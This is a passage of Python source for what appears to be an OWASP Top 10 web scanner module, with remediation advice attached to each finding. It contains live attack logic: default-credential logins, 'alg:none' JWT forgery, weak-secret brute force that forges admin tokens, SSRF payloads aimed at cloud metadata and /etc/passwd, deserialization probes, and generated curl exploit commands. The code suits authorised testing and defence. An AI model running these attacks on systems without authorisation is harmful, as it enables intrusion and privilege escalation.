                                  f'Field reflected in response — server accepted privileged field\n'
                                  f'Response: {r.text[:200]}'),
                            extra={'exploit_cmd': f'curl -sk -X PUT -H "Content-Type: application/json" '
                                                  f'-d \'{{{json.dumps(field)}: {json.dumps(val)}}}\' "{url}"'},
                            remediation='Use allowlists for accepted body fields (never bind entire request body to model). '
                                        'Explicitly specify which fields are user-settable.',
                        ))
                        break
            except Exception:
                pass

    return findings


# ═══════════════════════════════════════════════════════════════════════════════
# A05 — Security Misconfiguration
# ═══════════════════════════════════════════════════════════════════════════════

_EXPOSED_FILES = [
    ('/.git/HEAD',                  'ref: refs/heads', 'Git repository exposed'),
    ('/.git/config',                '[core]',          'Git config exposed'),
    ('/.env',                       None,              '.env file exposed'),
    ('/.env.local',                 None,              '.env.local exposed'),
    ('/.env.production',            None,              '.env.production exposed'),
    ('/.DS_Store',                  None,              '.DS_Store exposed (macOS)'),
    ('/web.config',                 '<configuration>', 'web.config exposed (IIS)'),
    ('/phpinfo.php',                'PHP Version',     'phpinfo() exposed'),
    ('/info.php',                   'PHP Version',     'phpinfo() exposed'),
    ('/test.php',                   'PHP',             'test.php exposed'),
    ('/backup.zip',                 None,              'Backup archive exposed'),
    ('/backup.tar.gz',              None,              'Backup archive exposed'),
    ('/dump.sql',                   'INSERT INTO',     'SQL dump exposed'),
    ('/db.sql',                     'INSERT INTO',     'SQL dump exposed'),
    ('/.htpasswd',                  None,              '.htpasswd exposed'),
    ('/WEB-INF/web.xml',           '<?xml',           'WEB-INF/web.xml exposed'),
    ('/actuator/env',               'activeProfiles',  'Spring Actuator env exposed'),
    ('/actuator/heapdump',          None,              'Spring heapdump exposed'),
    ('/server-status',              'Apache Server',   'Apache server-status exposed'),
    ('/nginx_status',               'Active connections', 'nginx status exposed'),
    ('/.well-known/security.txt',   None,              'Security.txt found (info)'),
    ('/crossdomain.xml',            None,              'crossdomain.xml found'),
    ('/clientaccesspolicy.xml',     None,              'clientaccesspolicy.xml found'),
    ('/api/swagger-ui.html',        'swagger-ui',      'Swagger UI exposed'),
    ('/swagger-ui.html',            'swagger-ui',      'Swagger UI exposed'),
    ('/graphql',                    '__schema',        'GraphQL endpoint exposed'),
    ('/robots.txt',                 None,              'robots.txt (enumerate disallowed paths)'),
    ('/sitemap.xml',                None,              'sitemap.xml (enumerates all pages)'),
]


def _scan_a05(base_url: str, logger: WebBoxLogger, config: Dict) -> List[Dict]:
    findings: List[Dict] = []
    custom = config.get('owasp_payloads', {})

    # Merge custom exposed file paths — format: "/path"  OR  "/path::indicator::label"
    exposed_files = list(_EXPOSED_FILES)
    for raw in custom.get('A05', []):
        raw = raw.strip()
        if not raw:
            continue
        parts = raw.split('::')
        path  = parts[0]
        ind   = parts[1] if len(parts) > 1 else None
        lbl   = parts[2] if len(parts) > 2 else f'Custom path: {path}'
        exposed_files.append((path, ind, lbl))

    # ── Exposed sensitive files ───────────────────────────────────────────────
    logger.info(f'[owasp/A05] Testing {len(exposed_files)} file paths')
    for path, indicator, label in exposed_files:
        url = base_url.rstrip('/') + path
        try:
            r = _SESSION.get(url, timeout=TIMEOUT)
            if r.status_code == 200:
                hit = (indicator is None or indicator in r.text)
                if hit:
                    sev = 'critical' if any(kw in path for kw in ('.git', '.env', 'dump.sql', 'db.sql', 'heapdump')) else \
                          'high'    if any(kw in path for kw in ('config', 'htpasswd', 'actuator', 'phpinfo')) else \
                          'medium'
                    findings.append(_finding(
                        severity=sev,
                        title=f'Security Misconfiguration — {label}',
                        desc=(f'URL: {url}\nHTTP 200 — {label}\n'
                              f'Excerpt: {r.text[:200]}'),
                        extra={'exploit_cmd': f'curl -sk "{url}"'},
                        remediation=f'Remove or restrict access to {path}. '
                                    'Configure web server to deny access to sensitive files.',
                    ))
        except Exception:
            pass

    # ── HTTP TRACE method enabled ─────────────────────────────────────────────
    logger.info('[owasp/A05] Testing HTTP TRACE method')
    try:
        r = _SESSION.request('TRACE', base_url, timeout=TIMEOUT,
                             headers={'X-Custom-Header': 'WEBBOX-TRACE-TEST'})
        if r.status_code == 200 and 'WEBBOX-TRACE-TEST' in r.text:
            findings.append(_finding(
                severity='medium',
                title='Security Misconfiguration — HTTP TRACE method enabled (XST risk)',
                desc=f'HTTP TRACE {base_url} → 200\n'
                     'TRACE reflects request headers — enables Cross-Site Tracing (XST) '
                     'which can steal HttpOnly cookies.',
                remediation='Disable HTTP TRACE/TRACK methods in your web server configuration.',
            ))
    except Exception:
        pass

    # ── Directory listing ─────────────────────────────────────────────────────
    listing_paths = ['/images/', '/uploads/', '/files/', '/static/', '/assets/', '/media/', '/backup/']
    for path in listing_paths:
        url = base_url.rstrip('/') + path
        try:
            r = _SESSION.get(url, timeout=TIMEOUT)
            if r.status_code == 200 and any(
                kw in r.text.lower() for kw in ('index of', 'parent directory', '<a href="..">',)
            ):
                findings.append(_finding(
                    severity='medium',
                    title=f'Security Misconfiguration — Directory listing enabled: {path}',
                    desc=f'URL: {url}\nDirectory index exposed — attacker can enumerate all files.',
                    remediation='Disable directory listing (Options -Indexes in Apache, autoindex off in nginx).',
                ))
        except Exception:
            pass

    # ── Verbose error messages ────────────────────────────────────────────────
    error_triggers = [
        "/'", '/?debug=1', '/?id=\'', '/undefined', '/NaN', '/%00',
    ]
    for suffix in error_triggers[:3]:
        url = base_url.rstrip('/') + suffix
        try:
            r = _SESSION.get(url, timeout=TIMEOUT)
            if any(kw in r.text for kw in (
                'Traceback', 'stack trace', 'Exception in', 'SyntaxError',
                'undefined method', 'You have an error in your SQL syntax',
                'ORA-', 'pg_query()', 'mysql_fetch',
            )):
                findings.append(_finding(
                    severity='medium',
                    title=f'Security Misconfiguration — Verbose error / stack trace exposed',
                    desc=f'URL: {url}\nVerbose error message reveals internal paths/code:\n{r.text[:300]}',
                    remediation='Disable debug mode in production. '
                                'Return generic error pages. Log detailed errors server-side only.',
                ))
                break
        except Exception:
            pass

    return findings


# ═══════════════════════════════════════════════════════════════════════════════
# A06 — Vulnerable and Outdated Components
# ═══════════════════════════════════════════════════════════════════════════════

def _scan_a06(base_url: str, logger: WebBoxLogger, config: Dict) -> List[Dict]:
    findings: List[Dict] = []

    # ── Server version detection ──────────────────────────────────────────────
    logger.info('[owasp/A06] Detecting server/framework versions')
    try:
        r = _SESSION.get(base_url, timeout=TIMEOUT)
        server = r.headers.get('Server', '')
        powered = r.headers.get('X-Powered-By', '')
        aspnet  = r.headers.get('X-AspNet-Version', '')
        aspnetmvc = r.headers.get('X-AspNetMvc-Version', '')

        for header_name, header_val in [
            ('Server', server), ('X-Powered-By', powered),
            ('X-AspNet-Version', aspnet), ('X-AspNetMvc-Version', aspnetmvc)
        ]:
            if header_val:
                findings.append(_finding(
                    severity='medium',
                    title=f'Vulnerable Components — Version disclosed via {header_name}: {header_val}',
                    desc=f'Header: {header_name}: {header_val}\n'
                         'Disclosed version allows targeted exploitation of known CVEs.',
                    remediation=f'Remove {header_name} header from server config. '
                                'Keep server software up to date.',
                ))
    except Exception:
        pass

    # ── nuclei CVE scan ──────────────────────────────────────────────────────
    logger.info('[owasp/A06] Running nuclei CVE templates')
    try:
        out_file = tempfile.mktemp(suffix='.json')
        subprocess.run(
            ['nuclei', '-u', base_url, '-silent',
             '-t', 'cves', '-t', 'vulnerabilities',
             '-severity', 'critical,high,medium',
             '-json', '-o', out_file,
             '-timeout', '8', '-rate-limit', '30'],
            capture_output=True, timeout=300,
        )
        if os.path.exists(out_file):
            with open(out_file) as f:
                for line in f:
                    try:
                        entry = json.loads(line.strip())
                        sev = entry.get('info', {}).get('severity', 'info').lower()
                        name = entry.get('info', {}).get('name', 'Unknown CVE')
                        url  = entry.get('matched-at', base_url)
                        cve_id = entry.get('info', {}).get('classification', {}).get('cve-id', [])
                        desc = entry.get('info', {}).get('description', '')
                        findings.append(_finding(
                            severity=sev,
                            title=f'Vulnerable Component — {name}',
                            desc=(f'CVE: {", ".join(cve_id) if cve_id else "N/A"}\n'
                                  f'URL: {url}\n{desc}'),
                            remediation='Update the affected component to the latest patched version.',
                        ))
                    except Exception:
                        pass
            os.unlink(out_file)
        logger.info(f'[owasp/A06] nuclei CVE scan: {len([f for f in findings if "CVE" in f.get("title","")])} finding(s)')
    except FileNotFoundError:
        logger.warning('[owasp/A06] nuclei not found — '
                       'install: go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest')
    except subprocess.TimeoutExpired:
        logger.warning('[owasp/A06] nuclei timed out')
    except Exception as e:
        logger.warning(f'[owasp/A06] nuclei error: {e}')

    return findings


# ═══════════════════════════════════════════════════════════════════════════════
# A07 — Identification and Authentication Failures
# ═══════════════════════════════════════════════════════════════════════════════

_WEAK_JWT_SECRETS = [
    'secret', 'password', '123456', 'admin', 'key', 'jwt', 'token',
    'qwerty', 'abc123', 'letmein', 'changeme', 'default', 'test',
    '', 'null', 'undefined', 'supersecret', 'mysecret',
]


def _scan_a07(base_url: str, logger: WebBoxLogger, config: Dict) -> List[Dict]:
    findings: List[Dict] = []
    custom = config.get('owasp_payloads', {})

    # Merge custom JWT secrets into the brute-force list
    extra_secrets = [s.strip() for s in custom.get('A07', []) if s.strip()]
    if extra_secrets:
        _WEAK_JWT_SECRETS.extend(extra_secrets)
        logger.info(f'[owasp/A07] Added {len(extra_secrets)} custom JWT secret(s)')

    # ── JWT attacks ───────────────────────────────────────────────────────────
    logger.info(f'[owasp/A07] Testing JWT vulnerabilities ({len(_WEAK_JWT_SECRETS)} secrets)')

    # Get a JWT from login or config
    jwt_token = _extract_jwt_from_config(config)
    if jwt_token:
        findings.extend(_test_jwt_attacks(base_url, jwt_token, logger))
    else:
        # Try to get a JWT by calling common login endpoints
        jwt_token = _try_get_jwt(base_url, logger)
        if jwt_token:
            findings.extend(_test_jwt_attacks(base_url, jwt_token, logger))

    # ── Session fixation ──────────────────────────────────────────────────────
    logger.info('[owasp/A07] Testing session fixation')
    login_paths = ['/login', '/signin', '/auth']
    for path in login_paths:
        url = base_url.rstrip('/') + path
        try:
            # Check if session ID changes after login
            pre = _SESSION.get(url, timeout=TIMEOUT)
            pre_cookies = dict(pre.cookies)

            post = _SESSION.post(url, data={
                'username': 'admin', 'password': 'admin',
            }, timeout=TIMEOUT)
            post_cookies = dict(post.cookies)

            if pre_cookies and post_cookies:
                # Session should regenerate after login
                for name, val in pre_cookies.items():
                    if name in post_cookies and post_cookies[name] == val:
                        if post.status_code in (200, 302):
                            findings.append(_finding(
                                severity='high',
                                title=f'Auth Failure — Possible session fixation at {path}',
                                desc=f'Cookie "{name}" not regenerated after login attempt\n'
                                     f'Pre-login: {name}={val}\nPost-login: {name}={post_cookies[name]}',
                                remediation='Regenerate session ID on every successful authentication. '
                                            'Invalidate old session tokens after login.',
                            ))
        except Exception:
            pass

    # ── Password in URL ───────────────────────────────────────────────────────
    try:
        r = _SESSION.get(base_url, timeout=TIMEOUT)
        pwd_urls = re.findall(
            r'href=["\'][^"\']*(?:password|passwd|pwd)=[^"\']+["\']',
            r.text, re.IGNORECASE
        )
        for u in pwd_urls:
            findings.append(_finding(
                severity='high',
                title='Auth Failure — Password transmitted in URL',
                desc=f'Found password in URL: {u[:200]}\n'
                     'Passwords in URLs appear in server logs, browser history, and referrer headers.',
                remediation='Use POST requests for credential submission. Never put passwords in URLs.',
            ))
    except Exception:
        pass

    # ── Weak session token entropy ────────────────────────────────────────────
    try:
        sessions = []
        for _ in range(5):
            r = _SESSION.get(base_url, timeout=TIMEOUT)
            for cookie in r.cookies:
                if any(kw in cookie.name.lower() for kw in ('session', 'sess', 'sid', 'auth', 'token')):
                    sessions.append(cookie.value)
            time.sleep(0.1)

        if sessions:
            avg_len = sum(len(s) for s in sessions) / len(sessions)
            if avg_len < 16:
                findings.append(_finding(
                    severity='high',
                    title=f'Auth Failure — Session token too short (avg {avg_len:.0f} chars)',
                    desc=f'Session tokens observed: {sessions}\n'
                         'Short tokens are brute-forceable.',
                    remediation='Generate session tokens using cryptographically secure random '
                                'functions with at least 128 bits of entropy.',
                ))
    except Exception:
        pass

    return findings


def _extract_jwt_from_config(config: Dict) -> Optional[str]:
    """Extract JWT from config cookie/header strings."""
    for key in ('idor_cookie_a', 'idor_header_a', 'cookie', 'header'):
        val = config.get(key, '')
        if val:
            m = re.search(r'eyJ[A-Za-z0-9_\-]+\.eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+', val)
            if m:
                return m.group()
    return None


def _try_get_jwt(base_url: str, logger: WebBoxLogger) -> Optional[str]:
    """Try to get a JWT by calling login endpoints with test credentials."""
    test_creds = [
        {'username': 'admin', 'password': 'admin'},
        {'email': 'admin@test.com', 'password': 'admin'},
        {'user': 'test', 'password': 'test'},
    ]
    login_paths = ['/api/login', '/api/auth', '/auth/login', '/api/v1/login']
    for path in login_paths:
        url = base_url.rstrip('/') + path
        for cred in test_creds:
            try:
                r = _SESSION.post(url, json=cred,
                                  headers={'Content-Type': 'application/json'}, timeout=TIMEOUT)
                if r.status_code == 200:
                    m = re.search(r'eyJ[A-Za-z0-9_\-]+\.eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+',
                                  r.text)
                    if m:
                        logger.info(f'[owasp/A07] Obtained JWT from {path}')
                        return m.group()
            except Exception:
                pass
    return None


def _test_jwt_attacks(base_url: str, token: str, logger: WebBoxLogger) -> List[Dict]:
    findings: List[Dict] = []
    parts = token.split('.')
    if len(parts) != 3:
        return findings

    header_b64, payload_b64, signature = parts

    # Decode header
    try:
        padded = header_b64 + '=' * (-len(header_b64) % 4)
        header = json.loads(base64.urlsafe_b64decode(padded))
        payload_padded = payload_b64 + '=' * (-len(payload_b64) % 4)
        payload = json.loads(base64.urlsafe_b64decode(payload_padded))
    except Exception:
        return findings

    logger.info(f'[owasp/A07] JWT header: {header}, payload keys: {list(payload.keys())}')

    # ── Algorithm: none attack ────────────────────────────────────────────────
    none_header = base64.urlsafe_b64encode(
        json.dumps({'alg': 'none', 'typ': 'JWT'}).encode()
    ).decode().rstrip('=')

    # Make payload admin
    modified_payload = dict(payload)
    for field in ('role', 'is_admin', 'admin', 'privilege', 'user_type', 'isAdmin'):
        if field in modified_payload:
            modified_payload[field] = 'admin' if isinstance(modified_payload[field], str) else True

    mod_payload_b64 = base64.urlsafe_b64encode(
        json.dumps(modified_payload).encode()
    ).decode().rstrip('=')

    none_token = f'{none_header}.{mod_payload_b64}.'
    none_variations = [
        none_token,
        f'{none_header}.{mod_payload_b64}',  # no trailing dot
        none_token.replace('none', 'None'),
        none_token.replace('none', 'NONE'),
    ]

    # Test against common authenticated endpoints
    test_endpoints = ['/api/me', '/api/profile', '/api/admin', '/api/user',
                      '/api/v1/me', '/api/users']
    for endpoint in test_endpoints:
        url = base_url.rstrip('/') + endpoint
        for none_tok in none_variations:
            try:
                r = requests.get(url, headers={'Authorization': f'Bearer {none_tok}'},
                                 verify=False, timeout=TIMEOUT)
                if r.status_code == 200 and len(r.content) > 30:
                    findings.append(_finding(
                        severity='critical',
                        title='Auth Failure — JWT "alg:none" bypass accepted',
                        desc=(f'Endpoint: {url}\n'
                              f'JWT algorithm changed to "none" (unsigned token accepted)\n'
                              f'Modified payload: {json.dumps(modified_payload)}\n'
                              f'Response HTTP {r.status_code}: {r.text[:200]}\n'
                              f'EXPLOIT: Server accepts unsigned JWTs — full authentication bypass'),
                        extra={
                            'exploit_token': none_tok,
                            'exploit_cmd': f'curl -sk -H "Authorization: Bearer {none_tok}" "{url}"',
                        },
                        remediation='Explicitly reject "alg:none" in JWT validation. '
                                    'Use an allowlist of accepted algorithms (e.g. only HS256 or RS256). '
                                    'Never trust the algorithm specified in the JWT header.',
                    ))
                    return findings  # Confirmed — stop testing
            except Exception:
                pass

    # ── Weak secret brute force ───────────────────────────────────────────────
    if header.get('alg', '').upper() == 'HS256':
        logger.info('[owasp/A07] Brute-forcing JWT HS256 secret')
        try:
            import hmac, hashlib
            msg = f'{header_b64}.{payload_b64}'.encode()
            for secret in _WEAK_JWT_SECRETS:
                sig = base64.urlsafe_b64encode(
                    hmac.new(secret.encode(), msg, hashlib.sha256).digest()
                ).decode().rstrip('=')
                if sig == signature:
                    # Forge admin token with this secret
                    admin_payload = dict(payload)
                    for field in ('role', 'is_admin', 'admin', 'privilege'):
                        if field in admin_payload:
                            admin_payload[field] = 'admin' if isinstance(admin_payload[field], str) else True

                    admin_payload_b64 = base64.urlsafe_b64encode(
                        json.dumps(admin_payload).encode()
                    ).decode().rstrip('=')
                    admin_sig = base64.urlsafe_b64encode(
                        hmac.new(secret.encode(),
                                 f'{header_b64}.{admin_payload_b64}'.encode(),
                                 hashlib.sha256).digest()
                    ).decode().rstrip('=')
                    forged_token = f'{header_b64}.{admin_payload_b64}.{admin_sig}'

                    findings.append(_finding(
                        severity='critical',
                        title=f'Auth Failure — JWT signed with weak secret: "{secret}"',
                        desc=(f'JWT secret cracked: "{secret}"\n'
                              f'Original token forged with admin role\n'
                              f'Forged token: {forged_token[:80]}...\n'
                              f'USE: Authorization: Bearer {forged_token}'),
                        extra={
                            'jwt_secret': secret,
                            'forged_token': forged_token,
                            'exploit_cmd': f'curl -sk -H "Authorization: Bearer {forged_token}" "{base_url}/api/admin"',
                        },
                        remediation='Use cryptographically random JWT secrets with at least 256 bits of entropy. '
                                    'Rotate secrets immediately. Never use dictionary words as secrets.',
                    ))
                    break
        except Exception as e:
            logger.warning(f'[owasp/A07] JWT brute-force error: {e}')

    return findings


# ═══════════════════════════════════════════════════════════════════════════════
# A08 — Software and Data Integrity Failures
# ═══════════════════════════════════════════════════════════════════════════════

def _scan_a08(base_url: str, logger: WebBoxLogger, config: Dict) -> List[Dict]:
    findings: List[Dict] = []

    # ── Missing Subresource Integrity (SRI) ──────────────────────────────────
    logger.info('[owasp/A08] Checking Subresource Integrity (SRI)')
    try:
        r = _SESSION.get(base_url, timeout=TIMEOUT)
        # Find external scripts/styles without integrity attribute
        script_tags = re.findall(
            r'<script[^>]+src=["\']https?://(?!' + urlparse(base_url).netloc + r')[^"\']+["\'][^>]*>',
            r.text, re.IGNORECASE
        )
        style_tags = re.findall(
            r'<link[^>]+href=["\']https?://(?!' + urlparse(base_url).netloc + r')[^"\']+\.css["\'][^>]*>',
            r.text, re.IGNORECASE
        )

        for tag in script_tags[:5]:
            if 'integrity=' not in tag:
                src = re.search(r'src=["\']([^"\']+)["\']', tag)
                url_src = src.group(1) if src else tag[:80]
                findings.append(_finding(
                    severity='medium',
                    title=f'Data Integrity — External script loaded without SRI: {url_src[:60]}',
                    desc=(f'Script tag: {tag[:200]}\n'
                          'No "integrity" attribute — if CDN is compromised, attacker JS runs on your users.'),
                    remediation='Add integrity="sha384-..." and crossorigin="anonymous" to all external scripts.',
                ))

        for tag in style_tags[:3]:
            if 'integrity=' not in tag:
                href = re.search(r'href=["\']([^"\']+)["\']', tag)
                url_href = href.group(1) if href else tag[:80]
                findings.append(_finding(
                    severity='low',
                    title=f'Data Integrity — External stylesheet without SRI: {url_href[:60]}',
                    desc=f'No integrity check on external CSS. CSS can be used for data exfiltration.',
                    remediation='Add integrity hash to external CSS link tags.',
                ))
    except Exception:
        pass

    # ── Insecure deserialization indicators ──────────────────────────────────
    logger.info('[owasp/A08] Testing deserialization endpoints')
    deser_paths = [
        '/api/import', '/api/upload', '/api/deserialize',
        '/api/session', '/upload', '/import', '/restore',
    ]
    # Java serialized object magic bytes (base64 of rO0AB...)
    java_serial_b64 = 'rO0ABXNy'  # start of serialized Java object
    php_object = 'O:8:"stdClass":0:{}'

    for path in deser_paths:
        url = base_url.rstrip('/') + path
        for payload, ctype, label in [
            (java_serial_b64, 'application/octet-stream', 'Java serialized object'),
            (php_object, 'application/x-www-form-urlencoded', 'PHP serialized object'),
        ]:
            try:
                r = _SESSION.post(url, data=payload,
                                  headers={'Content-Type': ctype}, timeout=TIMEOUT)
                if r.status_code != 404 and r.status_code != 405:
                    if any(kw in r.text for kw in (
                        'ClassNotFoundException', 'unserialize', 'readObject',
                        'java.io', 'NotSerializableException'
                    )):
                        findings.append(_finding(
                            severity='high',
                            title=f'Data Integrity — Deserialization endpoint responds to {label}',
                            desc=f'URL: {url}\nHTTP {r.status_code} — Endpoint processes serialized data\n'
                                 f'Response: {r.text[:200]}',
                            remediation='Avoid deserializing untrusted data. '
                                        'Use JSON/XML instead of native serialization. '
                                        'If unavoidable, use integrity checks (HMAC) before deserializing.',
                        ))
            except Exception:
                pass

    return findings


# ═══════════════════════════════════════════════════════════════════════════════
# A09 — Security Logging and Monitoring Failures
# ═══════════════════════════════════════════════════════════════════════════════

def _scan_a09(base_url: str, logger: WebBoxLogger, config: Dict) -> List[Dict]:
    findings: List[Dict] = []
    logger.info('[owasp/A09] Checking logging and monitoring indicators')

    try:
        r = _SESSION.get(base_url, timeout=TIMEOUT)
        headers = r.headers

        # ── No Content-Security-Policy (indicates no security posture) ────────
        if 'Content-Security-Policy' not in headers:
            findings.append(_finding(
                severity='medium',
                title='Logging/Monitoring — No Content-Security-Policy header',
                desc='Absence of CSP suggests minimal security hardening. '
                     'CSP violations are a key monitoring source for injection attacks.',
                remediation="Add 'Content-Security-Policy' header with report-uri/report-to directive "
                            "to receive violation reports and detect injection attempts.",
            ))

        # ── Verbose stack traces (already in A05, but also an A09 issue) ─────
        for suffix in ("/?test=<script>", "/INVALID_PATH_404_TEST"):
            try:
                err_r = _SESSION.get(base_url.rstrip('/') + suffix, timeout=TIMEOUT)
                if any(kw in err_r.text for kw in (
                    'Traceback', 'at com.', 'at org.', 'System.Exception',
                    'unhandled exception', 'ErrorException', 'fatal error',
                    'Warning:', 'Notice:', 'Debug info',
                )):
                    findings.append(_finding(
                        severity='medium',
                        title='Logging/Monitoring — Verbose errors exposed to user (A09)',
                        desc=f'Detailed error/stack trace returned to client:\n{err_r.text[:300]}\n'
                             'Attackers use error messages to fingerprint stack and plan attacks.',
                        remediation='Configure application to show generic error pages in production. '
                                    'Log detailed errors to server-side logging systems (SIEM/Splunk).',
                    ))
                    break
            except Exception:
                pass

        # ── Check for exposed monitoring dashboards ───────────────────────────
        monitor_paths = [
            '/kibana', '/grafana', '/prometheus', '/metrics',
            '/_cat/indices', '/_cluster/health',  # Elasticsearch
            '/api/health', '/health', '/admin/logs',
        ]
        for path in monitor_paths:
            url = base_url.rstrip('/') + path
            try:
                mr = _SESSION.get(url, timeout=TIMEOUT)
                if mr.status_code == 200 and len(mr.content) > 50:
                    ct = mr.headers.get('Content-Type', '')
                    if 'json' in ct or 'html' in ct:
                        findings.append(_finding(
                            severity='high',
                            title=f'Logging/Monitoring — Internal monitoring exposed: {path}',
                            desc=f'URL: {url}\nHTTP 200 — Monitoring/health endpoint publicly accessible\n'
                                 f'Excerpt: {mr.text[:200]}',
                            remediation='Restrict monitoring dashboards to internal networks / VPN only.',
                        ))
            except Exception:
                pass

    except Exception as e:
        logger.warning(f'[owasp/A09] Error: {e}')

    return findings


# ═══════════════════════════════════════════════════════════════════════════════
# A10 — Server-Side Request Forgery (SSRF)
# ═══════════════════════════════════════════════════════════════════════════════

# SSRF payloads — internal/metadata targets
_SSRF_TARGETS = [
    ('http://127.0.0.1/',              'localhost',  'Localhost access'),
    ('http://127.0.0.1:22/',           'SSH-',       'SSH service via SSRF'),
    ('http://127.0.0.1:6379/',         '-ERR',       'Redis via SSRF'),
    ('http://127.0.0.1:3306/',         '5.7',        'MySQL via SSRF'),
    ('http://169.254.169.254/latest/', 'ami-id',     'AWS EC2 metadata'),
    ('http://169.254.169.254/computeMetadata/', 'project', 'GCP metadata'),
    ('http://metadata.google.internal/', 'project',  'GCP metadata alt'),
    ('http://192.168.0.1/',            None,         'Internal network gateway'),
    ('http://10.0.0.1/',               None,         'Internal 10.x network'),
    ('http://0.0.0.0/',                None,         'Null route bypass'),
    ('http://[::1]/',                  None,         'IPv6 localhost'),
    ('file:///etc/passwd',             'root:x:',    'Local file via file:// scheme'),
]

_SSRF_PARAMS = [
    'url', 'redirect', 'next', 'link', 'src', 'source', 'dest', 'destination',
    'callback', 'return', 'returnTo', 'target', 'load', 'fetch', 'proxy',
    'webhook', 'endpoint', 'api', 'feed', 'data', 'image', 'avatar',
    'uri', 'resource', 'path', 'href', 'open', 'file', 'continue',
]

_SSRF_HEADERS = [
    'X-Forwarded-Host', 'X-Forwarded-For', 'X-Original-URL',
    'X-Custom-IP-Authorization', 'X-Real-IP', 'Referer', 'Origin',
    'X-Forwarded-Server', 'X-Host',
]


def _scan_a10(base_url: str, logger: WebBoxLogger, config: Dict) -> List[Dict]:
    findings: List[Dict] = []
    custom = config.get('owasp_payloads', {})

    # Merge custom SSRF targets — format: "http://target/"  OR  "http://target/::indicator::label"
    ssrf_targets = list(_SSRF_TARGETS)
    for raw in custom.get('A10', []):
        raw = raw.strip()
        if not raw:
            continue
        parts = raw.split('::')
        url   = parts[0]
        ind   = parts[1] if len(parts) > 1 else None
        lbl   = parts[2] if len(parts) > 2 else f'Custom SSRF: {url}'
        ssrf_targets.append((url, ind, lbl))

    logger.info(f'[owasp/A10] Testing SSRF ({len(ssrf_targets)} targets)')

    parameterized_urls = _collect_param_urls(base_url)

    # ── Parameter-based SSRF ──────────────────────────────────────────────────
    for target_url, indicator, label in ssrf_targets:
        # Test in common SSRF-prone params on base URL
        for param in _SSRF_PARAMS[:8]:
            test_url = f'{base_url}/?{param}={urllib.parse.quote(target_url)}'
            try:
                r = _SESSION.get(test_url, timeout=TIMEOUT + 2)
                if _ssrf_success(r.text, r.status_code, indicator, target_url):
                    findings.append(_finding(
                        severity='critical',
                        title=f'SSRF — Internal request via ?{param}= | {label}',
                        desc=(f'URL: {test_url}\n'
                              f'SSRF target: {target_url}\n'
                              f'Server made request to internal resource — '
                              f'response content leaked: {r.text[:300]}'),
                        extra={'exploit_cmd': f'curl -sk "{test_url}"',
                               'ssrf_target': target_url},
                        remediation='Validate and allowlist URLs before making server-side requests. '
                                    'Block requests to private IP ranges (10.x, 192.168.x, 169.254.x, 127.x). '
                                    'Use DNS rebinding protections and resolve + validate BEFORE connecting.',
                    ))
                    break
            except Exception:
                pass

        # Test in discovered parameterized URLs
        for url in list(parameterized_urls)[:10]:
            parsed = urlparse(url)
            for param_name in parse_qs(parsed.query).keys():
                if param_name.lower() in {p.lower() for p in _SSRF_PARAMS}:
                    qs = parse_qs(parsed.query, keep_blank_values=True)
                    qs[param_name] = [target_url]
                    test_url2 = url.split('?')[0] + '?' + urlencode({k: v[0] for k, v in qs.items()})
                    try:
                        r2 = _SESSION.get(test_url2, timeout=TIMEOUT + 2)
                        if _ssrf_success(r2.text, r2.status_code, indicator, target_url):
                            findings.append(_finding(
                                severity='critical',
                                title=f'SSRF — Internal request via discovered ?{param_name}= | {label}',
                                desc=(f'URL: {test_url2}\n'
                                      f'Evidence: {r2.text[:200]}'),
                                extra={'exploit_cmd': f'curl -sk "{test_url2}"'},
                                remediation='Validate and allowlist all URL parameters before server-side fetching.',
                            ))
                    except Exception:
                        pass

    # ── Header-based SSRF (Host header injection) ─────────────────────────────
    logger.info('[owasp/A10] Testing header-based SSRF')
    for ssrf_target, indicator, label in [
        ('169.254.169.254', 'ami-id', 'AWS metadata via Host header'),
        ('127.0.0.1', 'root:', 'Localhost via Host header'),
    ]:
        for header_name in _SSRF_HEADERS[:4]:
            try:
                r = _SESSION.get(base_url, timeout=TIMEOUT,
                                 headers={header_name: ssrf_target})
                if indicator and indicator in r.text:
                    findings.append(_finding(
                        severity='high',
                        title=f'SSRF — {header_name} injection leads to {label}',
                        desc=(f'Request header: {header_name}: {ssrf_target}\n'
                              f'Response contains: {indicator}\n'
                              f'Server uses client-supplied host for internal requests.'),
                        extra={
                            'exploit_cmd': f'curl -sk -H "{header_name}: {ssrf_target}" "{base_url}"',
                        },
                        remediation='Never use client-supplied host headers for server-side requests. '
                                    'Validate the Host header against an allowlist.',
                    ))
            except Exception:
                pass

    # ── Open Redirect → SSRF chain ───────────────────────────────────────────
    redirect_params = ['redirect', 'next', 'url', 'return', 'continue', 'goto', 'returnTo']
    for param in redirect_params[:5]:
        test_url = f'{base_url}/?{param}=http://169.254.169.254/latest/meta-data/'
        try:
            r = _SESSION.get(test_url, timeout=TIMEOUT, allow_redirects=False)
            location = r.headers.get('Location', '')
            if '169.254' in location or 'ami-id' in r.text:
                findings.append(_finding(
                    severity='high',
                    title=f'SSRF via Open Redirect — ?{param}= redirects to internal host',
                    desc=f'URL: {test_url}\nLocation: {location}\n'
                         'Open redirect can be chained to reach internal services.',
                    remediation='Validate redirect destinations against a strict allowlist of trusted domains.',
                ))
        except Exception:
            pass

    return findings


def _ssrf_success(body: str, status: int, indicator: Optional[str], target: str) -> bool:
    if status in (400, 405, 501):
        return False
    if indicator and indicator in body:
        return True
    # Generic SSRF indicators
    if 'Connection refused' in body and '127.0.0.1' in target:
        return True  # server tried to connect
    if status == 200 and '169.254' in target and len(body) > 10:
        return True
    return False


# ═══════════════════════════════════════════════════════════════════════════════
# Helpers
# ═══════════════════════════════════════════════════════════════════════════════

def _collect_param_urls(base_url: str) -> Set[str]:
    """Crawl the homepage and collect URLs with query parameters."""
    urls: Set[str] = set()
    try:
        r = _SESSION.get(base_url, timeout=TIMEOUT)
        raw_links = re.findall(r'href=["\']([^"\']+)["\']', r.text)
        for link in raw_links:
            if '?' in link and '=' in link:
                full = urljoin(base_url, link)
                if urlparse(full).netloc == urlparse(base_url).netloc:
                    urls.add(full)
    except Exception:
        pass
    return urls


def _finding(severity: str, title: str, desc: str,
             extra: Optional[Dict] = None,
             remediation: str = '') -> Dict:
    f = {
        'module':      MODULE_NAME,
        'type':        'owasp',
        'severity':    severity,
        'title':       title,
        'description': desc,
        'remediation': remediation,
    }
    if extra:
        f.update(extra)
    return f
